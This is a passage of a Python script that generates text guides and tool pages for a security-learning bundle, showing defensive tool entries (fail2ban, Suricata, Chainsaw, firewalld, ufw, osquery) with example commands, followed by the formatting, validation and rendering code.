  sudo systemctl enable --now fail2ban
  sudo fail2ban-client status                   # which jails are active
  sudo fail2ban-client status sshd              # banned IPs for a jail
  sudo fail2ban-client set sshd unbanip 1.2.3.4 # release an IP
  # config: /etc/fail2ban/jail.local  (copy from jail.conf, enable jails)

The defensive mirror of hydra/medusa from the passwords topic: it is exactly what
turns online guessing from 'slow' into 'pointless'.
Docs: man fail2ban-client · man jail.conf""")

TOOLS["suricata"] = dict(pkg="suricata", title="Suricata — network IDS/IPS", oneliner="Inspects traffic against rules to detect (or block) attacks.", body="""\
Suricata is a high-performance network intrusion-detection/-prevention engine: it
matches live or captured traffic against rule sets and alerts on known-bad
patterns — the defensive counterpart to the network and exploitation topics.

  sudo suricata -i eth0                         # live IDS on an interface
  suricata -r capture.pcap -l out/              # analyse a pcap into out/
  sudo suricata-update                          # fetch/refresh rule sets
  # read alerts: out/fast.log and out/eve.json

Point it at a span port or a pcap. Tune the rules — untuned IDS is alert noise.
Read eve.json with your log tooling. Great for watching your own lab under attack.
Docs: https://docs.suricata.io/""")

TOOLS["chainsaw"] = dict(pkg="chainsaw", title="Chainsaw — fast Windows log hunting", oneliner="Rapidly searches Windows event logs for signs of attack.", body="""\
Chainsaw triages Windows Event Logs (and Sigma rules) fast — the first-response
tool for 'what happened on this box', mapping events to known attacker behaviour.

  chainsaw hunt Security.evtx -s sigma/ --mapping mappings/sigma-event-logs-all.yml
  chainsaw search -t 'Event.System.EventID: 4625' Security.evtx   # failed logons
  chainsaw hunt ./evtx_logs/ -r rules/ --csv -o out/              # whole folder

Feed it .evtx files pulled from a host (see forensics). Sigma rules turn raw
events into named detections (e.g. 'password spraying'). Authorised IR only.
Docs: https://github.com/WithSecureLabs/chainsaw""")

TOOLS["firewalld"] = dict(pkg="firewalld", run="firewall-cmd", title="firewalld — zone-based firewall", oneliner="Manages the Linux firewall with zones and services (nftables backend).", body="""\
firewalld is a friendly front-end to the Linux firewall, organised into zones
(trusted, public, etc.) — a quick way to default-deny and open only what you need.

  sudo systemctl enable --now firewalld
  sudo firewall-cmd --get-active-zones
  sudo firewall-cmd --zone=public --add-service=ssh --permanent
  sudo firewall-cmd --zone=public --add-port=8080/tcp --permanent
  sudo firewall-cmd --reload
  sudo firewall-cmd --zone=public --list-all     # what is open

Reducing exposed ports is the cheapest, biggest defensive win (mirror of the
recon topic). ufw is a simpler alternative if you do not need zones.
Docs: man firewall-cmd""")

TOOLS["ufw"] = dict(pkg="ufw", title="ufw — uncomplicated firewall", oneliner="The simplest way to default-deny and open only the ports you need.", body="""\
ufw is a minimal front-end to the Linux firewall for when you just want to close
everything and open a few ports.

  sudo ufw default deny incoming
  sudo ufw default allow outgoing
  sudo ufw allow 22/tcp                          # or: sudo ufw allow ssh
  sudo ufw limit ssh                              # rate-limit SSH (anti-bruteforce)
  sudo ufw enable
  sudo ufw status verbose                         # review the rules

`default deny incoming` + only the ports you truly serve is most of host
firewalling. Use firewalld instead if you need zones or richer rules.
Docs: man ufw""")

TOOLS["osquery"] = dict(pkg="osquery", run="osqueryi", title="osquery — query your system with SQL", oneliner="Exposes OS state (processes, users, sockets) as SQL tables.", body="""\
osquery turns a machine's live state into SQL tables you can query — processes,
listening sockets, logged-in users, startup items, packages — the same questions
an attacker asks, answered for the defender across a fleet.

  osqueryi                                      # interactive SQL shell
  osquery> SELECT pid,name,path FROM processes WHERE on_disk=0;   # deleted-on-disk procs
  osquery> SELECT * FROM listening_ports;
  osquery> SELECT * FROM logged_in_users;
  osquery> SELECT name,path FROM startup_items;
  osqueryi "SELECT * FROM users;"               # one-shot query

'Processes running from a deleted binary' and 'unexpected listening ports' are
classic compromise indicators. osqueryd schedules queries across many hosts.
Docs: https://osquery.readthedocs.io/""")

# ---------------------------------------------------------------- text helpers
import re

# lines that start a new logical line inside a prose block (kept un-joined)
_LABEL = re.compile(r"^(Docs:|Flags:|Options:|Modes:|Practice|Note:|Tip:|See also|"
                    r"Warning:|Example|Install:|In the UI)")


def _wrap_prose(para):
    return textwrap.wrap(para, width=WIDTH, break_long_words=False,
                         break_on_hyphens=False) or [""]


def fmt(text, reflow=True):
    """Format free text for a .txt file. Blank lines separate blocks. A block
    with any 2-space-indented line (a command block or an aligned table) is kept
    verbatim; a prose block is re-joined and wrapped to WIDTH, except that
    label lines (Docs:, Flags:, Practice ...) start a fresh wrapped line."""
    out = []
    for block in re.split(r"\n[ \t]*\n", text):
        lines = [ln.rstrip() for ln in block.split("\n")]
        if not reflow or any(ln[:2] == "  " for ln in lines):
            out.extend(lines)                       # preformatted: verbatim
        else:
            para = []
            for ln in lines:
                if _LABEL.match(ln) and para:
                    out.extend(_wrap_prose(" ".join(para))); para = []
                para.append(ln.strip())
            if para:
                out.extend(_wrap_prose(" ".join(para)))
        out.append("")
    if out and out[-1] == "":
        out.pop()
    return "\n".join(out)


def heading(title, char="="):
    return f"{title}\n{char * min(len(title), WIDTH)}"


def bullets(items, marker="-"):
    lines = []
    for it in items:
        wrapped = textwrap.wrap(it, width=WIDTH - 2, break_long_words=False,
                                break_on_hyphens=False) or [""]
        lines.append(f"{marker} {wrapped[0]}")
        lines += [f"  {w}" for w in wrapped[1:]]
    return "\n".join(lines)


def numbered(items):
    lines = []
    for i, it in enumerate(items, 1):
        pre = f"{i}. "
        wrapped = textwrap.wrap(it, width=WIDTH - len(pre), break_long_words=False,
                                break_on_hyphens=False) or [""]
        lines.append(f"{pre}{wrapped[0]}")
        lines += [f"{' ' * len(pre)}{w}" for w in wrapped[1:]]
    return "\n".join(lines)


def concepts_block(pairs):
    lines = []
    for term, expl in pairs:
        wrapped = textwrap.wrap(expl, width=WIDTH - 4, break_long_words=False,
                                break_on_hyphens=False) or [""]
        lines.append(f"  {term}")
        lines += [f"      {w}" for w in wrapped]
        lines.append("")
    return "\n".join(lines).rstrip()


# ---------------------------------------------------------------- lookups
def tool_topics(name):
    return [slug for slug, t in TOPICS.items() if name in t["tools"]]


def topic_oneliner(t):
    return t["intro"].split(".")[0].strip() + "."


def validate():
    errs = []
    used = set()
    for slug, t in TOPICS.items():
        for key in ("title", "intro", "concepts", "workflow", "defense", "pitfalls",
                    "practice", "tools"):
            if key not in t:
                errs.append(f"topic {slug}: missing '{key}'")
        for n in t.get("tools", []):
            used.add(n)
            if n not in TOOLS:
                errs.append(f"topic {slug}: tool '{n}' has no TOOLS entry")
    for n in TOOLS:
        if n not in used:
            errs.append(f"tool '{n}' is in TOOLS but no topic lists it")
    if errs:
        raise SystemExit("gen_sec validation failed:\n  " + "\n  ".join(errs))


def write(path, text):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    if not text.endswith("\n"):
        text += "\n"
    with open(path, "w") as f:
        f.write(text)


# ---------------------------------------------------------------- render
def render(out):
    validate()
    gdir, tdir = os.path.join(out, "guides"), os.path.join(out, "tools")
    order = list(TOPICS)

    # standalone documents (START-HERE, METHODOLOGY, ...)
    for slug, (fname, title, body) in DOCS.items():
        # the glossary is a hand-aligned two-column table: keep it verbatim
        shaped = fmt(body, reflow=(slug != "glossary"))
        text = f"{BANNER}\n\n{heading(title)}\n\n{shaped}\n"
        write(os.path.join(out, fname), text)

    # per-tool pages — how to USE one tool
    for name, d in sorted(TOOLS.items()):
        run = d.get("run", name)
        topics = ", ".join(tool_topics(name)) or "—"
        parts = [
            BANNER, "",
            heading(d["title"]),
            "",
            fmt(d["oneliner"]),
            "",
            f"  package:  {d['pkg']}",
            f"  run it:   {run}",
            f"  topics:   {topics}",
            "",
            heading("How to use it", "-"),
            "",
            fmt(d["body"]),
            "",
            hr(),
            "Only against systems you own or are authorised to test.",
            "Read the rules:  monodot-sec ethics      (or open LEGAL-AND-ETHICS.txt)",
        ]
        write(os.path.join(tdir, f"{name}.txt"), "\n".join(parts) + "\n")

    # per-topic guides — concepts, workflow, defence, pitfalls, tools (NO how-to)
    for slug, t in TOPICS.items():
        tl = t["tools"]
        parts = [
            BANNER, "",
            heading(f"{t['title']}  ({slug})"),
            "",
            fmt(t["intro"]),
            "",
            heading("Key ideas", "-"), "",
            concepts_block(t["concepts"]),
            "",
            heading("How the work actually goes", "-"), "",
            numbered(t["workflow"]),
            "",
            heading("The defender's view", "-"), "",
            bullets(t["defense"]),
            "",
            heading("Beginner pitfalls", "-"), "",
            bullets(t["pitfalls"]),
            "",
            heading("Where to practise (legally)", "-"), "",
            bullets(t["practice"]),
            "",
            heading("Tools in this topic", "-"), "",
        ]
        for n in tl:
            parts.append(f"  {n:<22} {TOOLS[n]['oneliner']}")
        parts += [
            "",
            "This guide does not tell you how to RUN these — that is deliberate.",
            "Each tool has its own page with example commands:",
            "",
            f"    monodot-sec tool <name>        e.g. monodot-sec tool {tl[0]}",
            f"    (or open  tools/{tl[0]}.txt  in a text editor)",
            "",
            hr(),
            "Authorised testing only.  monodot-sec ethics  for the rules of the road.",
        ]
        write(os.path.join(gdir, f"{slug}.txt"), "\n".join(parts) + "\n")

    # ethics / banner file
    write(os.path.join(out, "ETHICS.txt"), f"{BANNER}\n\n{heading('The rules of the road')}\n\n{fmt(ETHICS)}\n")

    # package list (dedup; one package can provide several tools)
    pkgs = sorted({d["pkg"] for d in TOOLS.values()})
    write(os.path.join(out, "packages.txt"),
          "# monodot security tools — pacman packages (some need the [blackarch] repo)\n"
          + "\n".join(pkgs) + "\n")

    # index the monodot-sec program reads
    index = {
        "topics": {slug: {"title": TOPICS[slug]["title"],
                          "oneliner": topic_oneliner(TOPICS[slug]),
                          "tools": TOPICS[slug]["tools"]} for slug in order},
        "tools": {n: {"title": TOOLS[n]["title"], "pkg": TOOLS[n]["pkg"],
                      "run": TOOLS[n].get("run", n),
                      "oneliner": TOOLS[n]["oneliner"], "topics": tool_topics(n)}
                  for n in sorted(TOOLS)},
        "docs": {slug: {"title": DOCS[slug][1], "file": DOCS[slug][0]} for slug in DOCS},
    }
    write(os.path.join(out, "index.json"), json.dumps(index, indent=1) + "\n")

    print(f"wrote {len(DOCS)} docs, {len(TOPICS)} guides, {len(TOOLS)} tool pages, "
          f"{len(pkgs)} packages -> {out}")


def hr():
    return "-" * WIDTH


if __name__ == "__main__":
    render(sys.argv[1] if len(sys.argv) > 1 else "build")
